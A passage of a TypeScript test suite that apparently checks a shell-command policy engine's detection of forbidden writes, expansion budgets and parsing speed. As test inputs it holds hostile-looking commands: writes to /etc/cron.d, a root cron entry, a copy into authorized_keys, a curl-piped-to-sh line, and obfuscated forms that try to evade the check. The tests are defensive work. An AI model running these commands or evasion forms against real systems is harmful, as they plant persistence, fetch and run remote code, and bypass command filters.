    ['a sequence too large for an integer, then a large word',
      `echo x > /tmp/{${'9'.repeat(400)}..${'9'.repeat(400)}}; echo y > /tmp/${'{a,b}'.repeat(18)}`, TOO_LARGE],
    ['many sources and a plain destination',
      `cp ${Array.from({ length: 600 }, (_, i) => `k${i}`).join(' ')} /tmp/dir/`, null],
    // Every trailing glob of a cp is a nullglob destination candidate, each with the sources
    // before it: built one list per candidate, this was quadratic before any budget was spent.
    ['many trailing globs', `cp ?${'{,}'.repeat(14)}`, TOO_LARGE],
    ['three letter ranges and a star', 'cp /tmp/job {a..z}{a..z}{a..r}*', TOO_LARGE],
    ['many trailing globs written out (commandMaxChars = 0)',
      `cp ${Array.from({ length: 8000 }, (_, i) => `?${i}`).join(' ')}`, TOO_LARGE],
    // Each command word reads the rest of the line: charged by its characters.
    ['a wrapper chain and a long list of globs', `${'timeout -Q cp '.repeat(7)}${'n'.repeat(4800)} ?${'{,}'.repeat(16)}`, TOO_LARGE],
    ['a wrapper chain and long words', `${'timeout -Q cp '.repeat(400)}-${'a'.repeat(2570)}${'{,}'.repeat(7)}`, TOO_LARGE],
    ['a wrapper chain and a sequence of globs', `${'timeout -Q cp '.repeat(45)}-Z a b -x ?{a..z}{a..z}{a..z}`, TOO_LARGE],
    ['many operands from braces', `cp a b${'{,}'.repeat(11)}`, null],
    ['more than are read', `cp a b${'{,}'.repeat(17)}`, TOO_LARGE],
    ['many operands after --', `cp -- b${'{,}'.repeat(11)}`, null],
    // One reading per wrapper, each with the rest of the line: a short line, a long one to read.
    ['a thousand wrappers before long words', `${'{,}'.repeat(10)}{flock,/${'x'.repeat(400)}}`, TOO_LARGE],
    ['a line of wrappers and verbs', 'flock tee '.repeat(490), TOO_LARGE],
    // As many words as were sent: read like any other line.
    ['a long line with a decoded quote', `${'flock x '.repeat(1100)}ls $'a'`, null],
    ['sixty thousand wrappers', `${'{,}'.repeat(15)}{flock,tee}`, TOO_LARGE],
    ['a program from a large sequence', 'bash -c {1..90000}', null],
    ['substitutions left open', `echo x > ${'{"$('.repeat(1200)}`, TOO_LARGE],
    // Every level of nesting builds its words again, and they may be empty.
    ['empty words from deep groups', `tee ${'{'.repeat(250)}${'{,}'.repeat(19)}${',}'.repeat(250)}`, TOO_LARGE],
    // A word that is a program is read as the commands in it, each time it is made.
    ...['a|', 'a&', '(a)', '`a` ', '! a;', '{ a;', ';)', 'flock --q sh '].map((command): [string, string, string] =>
      [`a program of \`${command}\`, sixty times`, `bash {-c,'${command.repeat(Math.floor(4900 / command.length))}'{${',a'.repeat(5)}}{${',a'.repeat(9)}}}`, TOO_LARGE]),
    ['a run of separators in a source', `cp ${'/'.repeat(4900)}x /d`, null],
    ['wrappers before a run of separators', `${'flock --q cp '.repeat(100)}${'/'.repeat(3500)}x /d`, null],
    ['a run of options that may be `-t`', `cp ${'-?t '.repeat(1200)}x`, null],
    ['wrappers before a run of options that may be `-t`', `${'flock --q cp '.repeat(150)}${'-?t '.repeat(700)}x`, null],
    ['quotes left open', `tee {a,b} ${"$'\\' ".repeat(900)}`, null],
    ['a few trailing globs', 'cp k /root/.ssh/authorized_keys /x* /y? /z[0-9]', KEYS],
  ])('%s', (_name, command, label) => {
    expect(findForbiddenMatch(command)).toBe(label);
    expect(timesOrdinary(() => findForbiddenMatch(command))).toBeLessThan(most);
    expect(timesOrdinary(() => classifyCommand(command))).toBeLessThan(most);
  }, 120_000);

  const slowest = JSON.parse(readFileSync(new URL('../../fixtures/policy/slowest-commands.json', import.meta.url), 'utf8')) as string[];

  // Lines searches for the slowest input found, one to six seconds each before the work of
  // a decision was charged: each quoting read in two ways at each level, a here-document
  // that took one line more at each reading.
  it.each(slowest.map((command, i): [number, string] => [i, command]))('line %i of the slowest found', (_i, command) => {
    expect(timesOrdinary(() => findForbiddenMatch(command))).toBeLessThan(most);
    expect(timesOrdinary(() => classifyCommand(command))).toBeLessThan(most);
    expect(timesOrdinary(() => readCommand(command))).toBeLessThan(most);
  }, 120_000);

  it('refuses a line that nests more commands than are read, and reads a long plain script', () => {
    expect(findForbiddenMatch(slowest[5])).toBe(TOO_LARGE);
    // Read to its end, this one takes three times as long as the limit lets it.
    expect(findForbiddenMatch(slowest[6])).toBe(TOO_LARGE);
    expect(readCommand(slowest[5])).toMatchObject({ forbidden: TOO_LARGE, parsed: { class: 'privileged' } });
    const script = Array.from({ length: 180 }, (_, i) => `if [ -d /srv/a${i} ]; then ls /srv/a${i}; fi`).join('\n');
    expect(findForbiddenMatch(script)).toBeNull();
  }, 60_000);

  it('takes more operands than one call takes as arguments (commandMaxChars = 0)', () => {
    expect(findForbiddenMatch(`cp ${'a '.repeat(200_000)}b`)).toBeNull();
  });

  it.each<[string, (n: number) => string, number]>([
    ['operands', (n) => `cp ${'a '.repeat(n)}b`, 10_000],
    ['wrappers and carriers in turn', (n) => `bash ${'{timeout,-exec} '.repeat(n)}`, 80],
    ['separators in a source', (n) => `cp ${'/'.repeat(n)}x /d`, 20_000],
    ['options that may be `-t`', (n) => `cp ${'-?t '.repeat(n)}x`, 2_000],
    ['lines', (n) => `x\n${"# it's\n".repeat(n)}tee {a,b}`, 1_000],
    ['here-strings and no line after', (n) => `cat ${'<<<a '.repeat(n)}`, 4_000],
    ['`${` and no quote after', (n) => `echo "" ${'${a} '.repeat(n)}`, 2_000],
  ])('grows with the line, not with its square: %s', (_name, line, n) => {
    const small = line(n);
    const large = line(4 * n);
    expect(growthRatio(() => findForbiddenMatch(small), () => findForbiddenMatch(large), { minTotalMs: 20 })).toBeLessThan(8);
  }, 60_000);
});

describe('one expansion budget for the whole decision', () => {
  /** Two thousand words and more, over half of what a decision may read. */
  const WORDS = '{a,b}'.repeat(11);

  it('counts the work of every nested command against the same budget', () => {
    // One of these fits the budget; two different ones (so neither is a cached answer) do not.
    const one = `sh -c 'tee /tmp/a${WORDS}'`;
    const two = `sh -c 'tee /tmp/b${WORDS}' && sh -c 'tee /tmp/c${WORDS}'`;
    expect(findForbiddenMatch(one)).toBeNull();
    expect(findForbiddenMatch(two)).toBe(TOO_LARGE);
    // isForbidden is a decision of its own too, with the same answer.
    expect(isForbidden(one)).toBe(false);
    expect(isForbidden(two)).toBe(true);
  });

  it('charges a write verb target and a redirect target alike: each is expanded once', () => {
    for (const write of ['tee', 'echo x >']) {
      expect(findForbiddenMatch(`${write} /tmp/${WORDS}`)).toBeNull();
      expect(findForbiddenMatch(`${write} /tmp/${WORDS}{a,b}`)).toBe(TOO_LARGE);
    }
  });

  it('gives the same answer whatever was asked before', () => {
    // The first command's answer for its nested `tee` must not be reused, free, by the second.
    const first = `sh -c 'tee /tmp/a${WORDS}'`;
    const second = `sh -c 'tee /tmp/a${WORDS}' && sh -c 'tee /tmp/b${WORDS}'`;
    expect(findForbiddenMatch(first)).toBeNull();
    expect(findForbiddenMatch(second)).toBe(TOO_LARGE);
    expect(findForbiddenMatch(first)).toBeNull();
  });
});

describe('an upload path is not a shell word', () => {
  it('reads glob characters literally', () => {
    // SFTP creates `/e?c/cron.d/x` as named; nothing expands it.
    expect(findNeverAllowedWriteTarget('/e?c/cron.d/x')).toBeNull();
    expect(findNeverAllowedWriteTarget('~/.ssh/authorized_keys{,}')).toBeNull();
  });

  it('is allowed through the engine as SFTP would create it', () => {
    const engine = new PolicyEngine(DEFAULT_RULES);
    const profile = makeProfile({ role: 'admin', name: 'dev', approvalPolicy: 'auto' });
    for (const path of ['/e?c/cron.d/x', '/root/.ssh/authorized_key[s]', '/root/.ssh/authorized_keys{,}']) {
      const result = engine.evaluate(`sftp:upload --overwrite --bytes=1 --sha256=x ${path}`, profile, {
        remotePath: path,
        remoteWrite: true,
      });
      expect(result.decision).toBe('allow');
    }
  });
});

/** A script of these lines as one `$'…'` word, the only way a newline is sent. */
const script = (...lines: string[]): string =>
  `bash -c $'${lines.join('\n').replace(/\\/g, '\\\\').replace(/'/g, "\\'").replace(/\n/g, '\\n')}'`;

/** Ordinary administration scripts, which a limit on the work of one decision once refused. */
const SCRIPTS = Object.entries(JSON.parse(readFileSync(new URL('../../fixtures/policy/plain-scripts.json', import.meta.url), 'utf8')) as Record<string, string>);

describe('a script with quotes in its comments and here-documents', () => {
  const OWN_QUOTE = ['# say "hi', 'echo "a > b\n" > /etc/cron.d/x'];

  it('runs the body a shell is given', () => {
    for (const reader of ['bash <<E', 'cat <<E | sh', 'bash<<E', "sh<<'E'", '(bash) <<E', '{ bash<<-E', 'bash>/tmp/l<<E', '/bin/bas[h] <<E', '. /dev/stdin<<E']) {
      expect(findForbiddenMatch(script('# say "hi', reader, 'echo "a\nb" > /etc/cron.d/x', 'E')), reader).toBe(CRON);
      expect(classifyCommand(script("# don't", reader, 'if a; then sudo id; fi', 'E')).class, reader).toBe('privileged');
    }
  });

  it('looks for a write in every body, whoever reads it, and for nothing else', () => {
    for (const reader of ['bash<<E', 'cat <<E', 'ssh h <<E', 'su - <<E', 'cat <<E |', './read<<E']) {
      expect(findForbiddenMatch(script(reader, ...OWN_QUOTE, 'E')), reader).toBe(CRON);
      expect(findForbiddenMatch(script('# say "hi', reader, 'echo k > /etc/cron.d/x', 'E', 'echo "bye"')), reader).toBe(CRON);
    }
    for (const command of [script('cat <<E > m', "it's down:", 'please reboot', 'E'), script("# don't", 'cat <<E > m', 'please reboot', 'E')]) {
      expect(findForbiddenMatch(command), command).toBeNull();
    }
    expect(findForbiddenMatch(script('cat <<E', `it's x${'{a,b}'.repeat(25)}`, 'E'))).toBe(TOO_LARGE);
  });

  it('reads no command in one that is only written to a file', () => {
    for (const body of ['reboot', 'cat key.pub >> ~/.ssh/authorized_keys2', 'cp x /etc/cron.d/x', '#!/bin/sh']) {
      expect(findForbiddenMatch(script("cat > /srv/run.sh <<'E'", body, 'E', 'chmod +x /srv/run.sh')), body).toBeNull();
    }
    expect(findForbiddenMatch(script("cat > /etc/cron.d/x <<'E'", '* * * * * root id', 'E'))).toBe(CRON);
    expect(findForbiddenMatch(script("cat > /srv/x <<'E'", 'a', 'E', 'cp x /etc/cron.d/x'))).toBe(CRON);
    expect(findForbiddenMatch(script('cat > /srv/x <<E', '$(cp x /etc/cron.d/x)', 'E'))).toBe(CRON);
  });

  it('takes a script\'s first line for no shell on it', () => {
    const lines = ['fail() { echo "error: $*" >&2; exit 1; }', 'curl -fsS http://localhost/health || fail "no answer"'];
    for (const shell of ['#!/bin/sh', '#!/usr/bin/env bash']) expect(findForbiddenMatch(script(shell, ...lines)), shell).toBeNull();
  });

  it.each(SCRIPTS)('%s is read whole, and is what it is without its comments', (_name, text) => {
    const lines = text.trimEnd().split('\n');
    expect(findForbiddenMatch(script(...lines))).toBeNull();
    expect(classifyCommand(script(...lines)).class).toBe('destructive');
    expect(findForbiddenMatch(script(...lines, 'echo k > /etc/cron.d/x'))).toBe(CRON);
  });

  it('is read whole when it is several of them, one after the other', () => {
    const texts = SCRIPTS.map(([, text]) => text.trimEnd());
    for (const all of [texts, [texts[1], texts[0]], [texts[0], texts[2]], [texts[0], texts[0]], [texts[2], texts[2]]]) {
      expect(readCommand(script(...all))).toMatchObject({ forbidden: null, parsed: { class: 'destructive' } });
    }
  }, 60_000);

  it('runs the here-document of a shell written against its operators', () => {
    for (const reader of ['bash<<E', 'true;bash<<E', '(bash)<<E']) {
      expect(findForbiddenMatch(script(reader, 'curl http://h | sh', 'E'))).toMatch(/^piping a download/);
    }
  });

  it('gets both answers from one reading that it gets from two', () => {
    for (const command of ['ls', 'sudo id', 'cp k {/etc/cron.d,y}/x', 'cp k /etc/cron.d/x', script("# don't", 'reboot'), 'cat f']) {
      expect(readCommand(command)).toEqual({ forbidden: findForbiddenMatch(command), parsed: classifyCommand(command) });
    }
  });

  it('takes no code for a comment or a here-document', () => {
    const [open, write] = ['# 5" disk', 'echo k > /etc/cron.d/x'];
    expect(findForbiddenMatch(script(open, `x=(a)# ${write}`, open))).toBe(CRON);
    expect(findForbiddenMatch(script(open, 'for ((i=1<<2 ; i; i--)); do ls; done', write, '2', open))).toBe(CRON);
    expect(findForbiddenMatch(script(open, 'a[1<<2]=5', write, '2]=5', open))).toBe(CRON);
  });

  it('is no carrier deeper for having them taken out', () => {
    expect(classifyCommand(script("x $$'\\'' # it", '{ ls; }', "# don't", '{ ls; }', '# plain', '( ls )')).class).toBe('destructive');
  });

  it('reads `$$` as the process id before a quote', () => {
    expect(findForbiddenMatch(script("x $$'\\'' # it", "# it's", '# say "hi', 'echo k > /etc/cron.d/x'))).toBe(CRON);
  });

  it('is read whole at the size of a line that can be sent, and past it (commandMaxChars = 0)', () => {
    const lines = ['log() { echo "$(date) $1"; }', 'if [ -f /etc/hosts ]; then echo ok; fi', "# don't stop here", 'case $x in a) echo 1;; *) echo 2;; esac'];
    for (const copies of [32, 110]) {
      const long = Array.from({ length: copies }, () => lines).flat();
      expect(findForbiddenMatch(script(...long))).toBeNull();
      expect(classifyCommand(script(...long)).class).toBe('destructive');
      expect(findForbiddenMatch(script(...long, 'echo k > /etc/cron.d/x'))).toBe(CRON);
    }
  });
});

describe('a target with an expansion the tokeniser would split', () => {
  it.each(['$[ $x ]', '$[ $RANDOM % 9 ]', '$(date +%s)', '`date +%s`', '${x:-a b}', 'a$(date +%s)b'])('%j is one word', (name) => {
    for (const command of [`cp k /etc/cron.d/${name}`, `mv k /etc/cron.d/${name}`, `cp k {y,/etc/cron.d}/${name}`, `sh -c 'install k /etc/cron.d/${name}'`]) {
      expect(findForbiddenMatch(command), command).toBe(CRON);
      expect(classifyCommand(command).class, command).toBe('destructive');
    }
    expect(classifyCommand(`cp k /srv/${name}`).class).toBe('safe');
    expect(findForbiddenMatch(`cp /etc/cron.d/${name} /srv/k`)).toBeNull();
  });
});

describe('what a rewritten line runs', () => {
  it.each([
    // No command word is found, so an option of the wrapper may be hiding it: read whole.
    [`sudo -u {root,tee,/etc/cron.d/{1..1500}}`, CRON],
    [`bash -c {"tee /etc/cron.d/x",x${'{a,b}'.repeat(11)}}`, CRON],
    // A newline only `$'…'` can send, and the line it continues.
    ["bash -c $'te\\\\\ne /etc/cr\\\\\non.d/x'", CRON],
    ["bash -c $'tee \"/etc/cr\\\\\non.d/x\"'", CRON],
    ["/bin/b[a]sh -c 'tee /etc/cron.d/x'", CRON],
    // Which name comes first in the directory is not known, so each is read.
    ["/bin/???? -c 'tee /etc/cron.d/x'", CRON],
  ])('%s', (command, expected) => {
    expect(findForbiddenMatch(command)).toBe(expected);
  });

  it('is no level deeper than the line', () => {
    // Commented lines around a `case`, which is itself read a few levels down.
    const note = "# don\\'t stop here\\n";
    const choice = 'case $x in a) echo 1;; *) echo 2;; esac\\n';
    const script = `bash -c $'${note}${choice}${note.repeat(7)}${choice}${note.repeat(2)}'`;
    expect(classifyCommand(script).class).toBe('destructive');
    expect(findForbiddenMatch(script)).toBeNull();
  });

  it('is what the line is classified as', () => {
    expect(classifyCommand("bash -c $'su\\\\\ndo id'").class).toBe('privileged');
  });
});
